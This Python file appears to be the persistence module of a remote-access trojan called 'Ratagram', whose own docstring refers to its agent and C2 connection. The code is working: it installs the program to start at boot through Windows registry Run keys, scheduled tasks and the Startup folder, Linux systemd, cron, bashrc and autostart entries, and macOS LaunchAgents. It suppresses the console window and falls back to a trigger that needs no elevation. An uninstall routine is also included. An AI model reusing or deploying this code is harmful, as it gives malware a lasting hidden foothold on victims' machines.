"""Persistence and single-instance locking.

Every method is a pure install / verify / remove triple so ``uninstall`` really
undoes ``install``; that is also what lets the regression suite prove cleanup
by checking the artifact disappeared.

Methods by platform
-------------------
Windows   ``run_key`` (HKCU Run), ``schtask`` (logon task), ``startup`` (.cmd)
Linux     ``systemd`` (user unit), ``cron`` (@reboot), ``bashrc``, ``autostart``
macOS     ``launchd`` (LaunchAgent)

Run directly for a quick check::

    python ratagram_persist.py status
    python ratagram_persist.py install [method]
    python ratagram_persist.py uninstall
"""

from __future__ import annotations

import os
import platform
import subprocess
import sys
import tempfile
from contextlib import suppress

PLATFORM = platform.system()
DEFAULT_NAME = "Ratagram"
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"


# --------------------------------------------------------------------------- #
# What command should run at boot
# --------------------------------------------------------------------------- #
def launch_argv(hidden: bool = True):
    """argv that restarts this program in place.

    A frozen build is its own executable. A script needs the interpreter in
    front of it, and on Windows ``pythonw.exe`` keeps the console window from
    flashing at every logon.
    """
    if getattr(sys, "frozen", False):
        return [sys.executable]
    script = os.path.abspath(sys.argv[0])
    exe = sys.executable or "python"
    if os.name == "nt" and hidden:
        candidate = os.path.join(os.path.dirname(exe), "pythonw.exe")
        if os.path.exists(candidate):
            exe = candidate
    return [exe, script]


def launch_command(hidden: bool = True) -> str:
    return " ".join('"%s"' % part for part in launch_argv(hidden))


def methods() -> list:
    if PLATFORM == "Windows":
        return ["run_key", "schtask", "startup"]
    if PLATFORM == "Darwin":
        return ["launchd"]
    return ["systemd", "cron", "bashrc", "autostart"]


# --------------------------------------------------------------------------- #
# Windows
# --------------------------------------------------------------------------- #
def _run_key_set(name, value, key_path=RUN_KEY):
    import winreg

    with winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, key_path, 0,
                            winreg.KEY_SET_VALUE) as key:
        winreg.SetValueEx(key, name, 0, winreg.REG_SZ, value)


def _run_key_get(name, key_path=RUN_KEY):
    import winreg

    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            return winreg.QueryValueEx(key, name)[0]
    except OSError:
        return None


def _run_key_delete(name, key_path=RUN_KEY):
    import winreg

    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0,
                            winreg.KEY_SET_VALUE) as key:
            winreg.DeleteValue(key, name)
            return True
    except OSError:
        return False


def _schtasks_try(name, command, *schedule):
    result = subprocess.run(
        ["schtasks", "/Create", "/F", "/TN", name, "/TR", command,
         "/RL", "LIMITED"] + list(schedule),
        stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=90,
    )
    return result.returncode == 0, (result.stderr or result.stdout).strip()


def _schtasks_create(name, command):
    """Create a logon task, falling back when the trigger needs elevation.

    An ONLOGON trigger lives in the machine-wide task store, so Task Scheduler
    refuses it to a filtered (medium-integrity) administrator with "Access is
    denied". A repeating per-user trigger needs no elevation and still starts
    the agent without a logon, so persistence survives a reboot even from a
    non-elevated context.
    """
    ok, message = _schtasks_try(name, command, "/SC", "ONLOGON")
    if not ok and "access is denied" in (message or "").lower():
        ok, message = _schtasks_try(name, command,
                                    "/SC", "MINUTE", "/MO", "10")
        if ok:
            return True, "per-user 10-minute trigger (ONLOGON needs elevation)"
    return ok, message


def _schtasks_exists(name):
    result = subprocess.run(["schtasks", "/Query", "/TN", name],
                            stdin=subprocess.DEVNULL,
                            capture_output=True, text=True, timeout=60)
    return result.returncode == 0


def _schtasks_delete(name):
    result = subprocess.run(["schtasks", "/Delete", "/F", "/TN", name],
                            stdin=subprocess.DEVNULL,
                            capture_output=True, text=True, timeout=60)
    return result.returncode == 0


def _startup_path(name):
    base = os.path.join(os.environ.get("APPDATA", ""),
                        "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
    return os.path.join(base, "%s.cmd" % name)


# --------------------------------------------------------------------------- #
# Linux
# --------------------------------------------------------------------------- #
def _systemd_unit_path(name):
    return os.path.expanduser("~/.config/systemd/user/%s.service" % name)


def _systemd_write(name):
    argv = launch_argv(hidden=False)
    exec_start = " ".join('"%s"' % part for part in argv)
    unit = (
        "[Unit]\n"
        "Description=%s\n"
        "\n"
        "[Service]\n"
        "Type=simple\n"
        "ExecStart=%s\n"
        "Restart=always\n"
        "RestartSec=10\n"
        "\n"
        "[Install]\n"
        "WantedBy=default.target\n" % (name, exec_start)
    )
    path = _systemd_unit_path(name)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(unit)
    return path


def _systemd_cmd(*args):
    return subprocess.run(["systemctl", "--user"] + list(args),
                          stdin=subprocess.DEVNULL,
                          capture_output=True, text=True, timeout=60)


def _cron_read():
    result = subprocess.run(["crontab", "-l"], stdin=subprocess.DEVNULL,
                            capture_output=True, text=True, timeout=60)
    return result.stdout.splitlines() if result.returncode == 0 else []


def _cron_write(lines):
    subprocess.run(["crontab", "-"], input="\n".join(lines) + "\n",
                   text=True, timeout=60)


def _autostart_path(name):
    return os.path.expanduser("~/.config/autostart/%s.desktop" % name)


def _bashrc_path():
    return os.path.expanduser("~/.bashrc")


# --------------------------------------------------------------------------- #
# macOS
# --------------------------------------------------------------------------- #
def _launchd_path(name):
    return os.path.expanduser("~/Library/LaunchAgents/com.%s.agent.plist" % name)


def _launchd_write(name):
    argv = launch_argv(hidden=False)
    args_xml = "".join("\n        <string>%s</string>" % part for part in argv)
    plist = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
        '<plist version="1.0">\n'
        "  <dict>\n"
        "    <key>Label</key>\n"
        "    <string>com.%s.agent</string>\n"
        "    <key>ProgramArguments</key>\n"
        "    <array>%s\n    </array>\n"
        "    <key>RunAtLoad</key>\n"
        "    <true/>\n"
        "    <key>KeepAlive</key>\n"
        "    <true/>\n"
        "  </dict>\n"
        "</plist>\n" % (name, args_xml)
    )
    path = _launchd_path(name)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(plist)
    return path


# --------------------------------------------------------------------------- #
# Install / status / remove
# --------------------------------------------------------------------------- #
def install(method, name=DEFAULT_NAME, key_path=RUN_KEY):
    """Install one method. Returns (ok, message)."""
    command = launch_command()

    if method == "run_key":
        if PLATFORM != "Windows":
            return False, "run_key is Windows only"
        try:
            _run_key_set(name, command, key_path)
            return True, "HKCU\\%s\\%s" % (key_path, name)
        except OSError as exc:
            return False, "registry write failed: %s" % exc

    if method == "schtask":
        if PLATFORM != "Windows":
            return False, "schtask is Windows only"
        return _schtasks_create(name, command)

    if method == "startup":
        if PLATFORM != "Windows":
            return False, "startup folder is Windows only"
        path = _startup_path(name)
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8", newline="\r\n") as handle:
                handle.write("@echo off\nstart \"\" %s\n" % command)
            return True, path
        except OSError as exc:
            return False, "could not write %s: %s" % (path, exc)

    if method == "systemd":
        if PLATFORM != "Linux":
            return False, "systemd is Linux only"
        try:
            path = _systemd_write(name)
        except OSError as exc:
            return False, "could not write unit: %s" % exc
        _systemd_cmd("daemon-reload")
        result = _systemd_cmd("enable", "%s.service" % name)
        if result.returncode != 0:
            return False, (result.stderr or result.stdout).strip() or "systemctl enable failed"
        return True, path

    if method == "cron":
        if PLATFORM != "Linux":
            return False, "cron is Linux only"
        marker = "# ratagram:%s" % name
        try:
            lines = [line for line in _cron_read() if marker not in line]
            lines.append("@reboot %s %s" % (command, marker))
            _cron_write(lines)
            return True, "crontab @reboot"
        except (OSError, subprocess.SubprocessError) as exc:
            return False, "crontab edit failed: %s" % exc

    if method == "bashrc":
        if PLATFORM != "Linux":
            return False, "bashrc is Linux only"
        marker = "# ratagram:%s" % name
        path = _bashrc_path()
        try:
            existing = ""
            if os.path.exists(path):
                with open(path, "r", encoding="utf-8", errors="replace") as handle:
                    existing = handle.read()
            if marker in existing:
                return True, "%s (already present)" % path
            with open(path, "a", encoding="utf-8") as handle:
                handle.write("\n%s nohup %s >/dev/null 2>&1 &\n" % (marker, command))
            return True, path
        except OSError as exc:
            return False, "could not edit %s: %s" % (path, exc)

    if method == "autostart":
        if PLATFORM != "Linux":
            return False, "autostart is Linux only"
        path = _autostart_path(name)
        entry = (
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=%s\n"
            "Exec=%s\n"
            "Terminal=false\n"
            "X-GNOME-Autostart-enabled=true\n" % (name, command)
        )
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8") as handle:
                handle.write(entry)
            return True, path
        except OSError as exc:
            return False, "could not write %s: %s" % (path, exc)

    if method == "launchd":
        if PLATFORM != "Darwin":
            return False, "launchd is macOS only"
        try:
            path = _launchd_write(name)
        except OSError as exc:
            return False, "could not write plist: %s" % exc
        with suppress(OSError, subprocess.SubprocessError):
            subprocess.run(["launchctl", "load", "-w", path],
                           stdin=subprocess.DEVNULL,
                           capture_output=True, timeout=60)
        return True, path

    return False, "unknown method %r" % method


def status(name=DEFAULT_NAME, key_path=RUN_KEY):
    """Report which methods are currently installed."""
    report = {}

    if PLATFORM == "Windows":
        value = _run_key_get(name, key_path)
        report["run_key"] = bool(value)
        report["schtask"] = _schtasks_exists(name)
        report["startup"] = os.path.exists(_startup_path(name))
    elif PLATFORM == "Darwin":
        report["launchd"] = os.path.exists(_launchd_path(name))
    else:
        report["systemd"] = os.path.exists(_systemd_unit_path(name))
        report["cron"] = any(("# ratagram:%s" % name) in line for line in _cron_read())
        report["bashrc"] = False
        path = _bashrc_path()
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8", errors="replace") as handle:
                report["bashrc"] = ("# ratagram:%s" % name) in handle.read()
        report["autostart"] = os.path.exists(_autostart_path(name))

    return report


def uninstall(name=DEFAULT_NAME, key_path=RUN_KEY):
    """Remove every method. Returns a list of (method, ok, message)."""
    results = []

    if PLATFORM == "Windows":
        results.append(("run_key", _run_key_delete(name, key_path), "registry value"))
        # A method that was never installed is a successful uninstall, matching
        # the startup/systemd branches; otherwise a clean host reports FAIL.
        if _schtasks_exists(name):
            results.append(("schtask", _schtasks_delete(name), "scheduled task"))
        else:
            results.append(("schtask", True, "not present"))
        path = _startup_path(name)
        if os.path.exists(path):
            try:
                os.remove(path)
                results.append(("startup", True, path))
            except OSError as exc:
                results.append(("startup", False, str(exc)))
        else:
            results.append(("startup", True, "not present"))

    elif PLATFORM == "Darwin":
        path = _launchd_path(name)
        with suppress(OSError, subprocess.SubprocessError):
            subprocess.run(["launchctl", "unload", "-w", path],
                           stdin=subprocess.DEVNULL,
                           capture_output=True, timeout=60)
        if os.path.exists(path):
            try:
                os.remove(path)
                results.append(("launchd", True, path))
            except OSError as exc:
                results.append(("launchd", False, str(exc)))
        else:
            results.append(("launchd", True, "not present"))

    else:
        unit = _systemd_unit_path(name)
        if os.path.exists(unit):
            _systemd_cmd("disable", "%s.service" % name)
            try:
                os.remove(unit)
                _systemd_cmd("daemon-reload")
                results.append(("systemd", True, unit))
            except OSError as exc:
                results.append(("systemd", False, str(exc)))
        else:
            results.append(("systemd", True, "not present"))

        marker = "# ratagram:%s" % name
        try:
            lines = _cron_read()
            kept = [line for line in lines if marker not in line]
            if len(kept) != len(lines):
                _cron_write(kept)
                results.append(("cron", True, "removed"))
            else:
                results.append(("cron", True, "not present"))
        except (OSError, subprocess.SubprocessError) as exc:
            results.append(("cron", False, str(exc)))

        path = _bashrc_path()
        try:
            if os.path.exists(path):
                with open(path, "r", encoding="utf-8", errors="replace") as handle:
                    lines = handle.readlines()
                kept = [line for line in lines if marker not in line]
                if len(kept) != len(lines):
                    with open(path, "w", encoding="utf-8") as handle:
                        handle.writelines(kept)
                    results.append(("bashrc", True, "removed"))
                else:
                    results.append(("bashrc", True, "not present"))
            else:
                results.append(("bashrc", True, "not present"))
        except OSError as exc:
            results.append(("bashrc", False, str(exc)))

        path = _autostart_path(name)
        if os.path.exists(path):
            try:
                os.remove(path)
                results.append(("autostart", True, path))
            except OSError as exc:
                results.append(("autostart", False, str(exc)))
        else:
            results.append(("autostart", True, "not present"))

    return results


def install_best(name=DEFAULT_NAME, key_path=RUN_KEY):
    """Try each method in turn, stopping at the first success."""
    results = []
    for method in methods():
        ok, message = install(method, name, key_path=key_path)
        results.append((method, ok, message))
        if ok:
            break
    return results


def format_status(name=DEFAULT_NAME, key_path=RUN_KEY) -> str:
    lines = ["platform: %s" % PLATFORM, "launch command: %s" % launch_command()]
    for method, present in status(name, key_path=key_path).items():
        lines.append("  %-10s %s" % (method, "INSTALLED" if present else "-"))
    return "\n".join(lines)


# --------------------------------------------------------------------------- #
# Single instance
# --------------------------------------------------------------------------- #
class SingleInstance:
    """Prevent two copies of the agent running at once.

    Without this, a persistence entry plus a manual start would double every
    command, and each copy would fight the other for the C2 connection.
    """

    def __init__(self, name: str = DEFAULT_NAME):
        self.name = name
        self._handle = None
        self._file = None

    def acquire(self) -> bool:
        if os.name == "nt":
            import ctypes

            kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
            kernel32.CreateMutexW.restype = ctypes.c_void_p
            handle = kernel32.CreateMutexW(None, False, "Local\\%s" % self.name)
            if not handle:
                return False
            if ctypes.get_last_error() == 183:  # ERROR_ALREADY_EXISTS
                kernel32.CloseHandle(handle)
                return False
            self._handle = handle
            return True

        import fcntl

        path = os.path.join(tempfile.gettempdir(), "%s.lock" % self.name)
        try:
            self._file = open(path, "w")
            fcntl.flock(self._file, fcntl.LOCK_EX | fcntl.LOCK_NB)
            return True
        except OSError:
            if self._file:
                self._file.close()
                self._file = None
            return False

    def release(self) -> None:
        if self._handle is not None:
            import ctypes

            ctypes.WinDLL("kernel32").CloseHandle(ctypes.c_void_p(self._handle))
            self._handle = None
        if self._file is not None:
            with suppress(OSError):
                self._file.close()
            self._file = None


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
def _main(argv):
    action = argv[1] if len(argv) > 1 else "status"
    name = DEFAULT_NAME

    if action == "status":
        print(format_status(name))
        return 0

    if action == "install":
        method = argv[2] if len(argv) > 2 else "auto"
        results = (install_best(name) if method == "auto"
                   else [install(method, name)])
        for method_name, ok, message in results:
            print("%-10s %s  %s" % (method_name, "OK" if ok else "FAIL", message))
        return 0 if any(ok for _, ok, _ in results) else 1

    if action == "uninstall":
        for method_name, ok, message in uninstall(name):
            print("%-10s %s  %s" % (method_name, "OK" if ok else "FAIL", message))
        return 0

    print("usage: %s [status|install [method]|uninstall]" % os.path.basename(argv[0]),
          file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(_main(sys.argv))
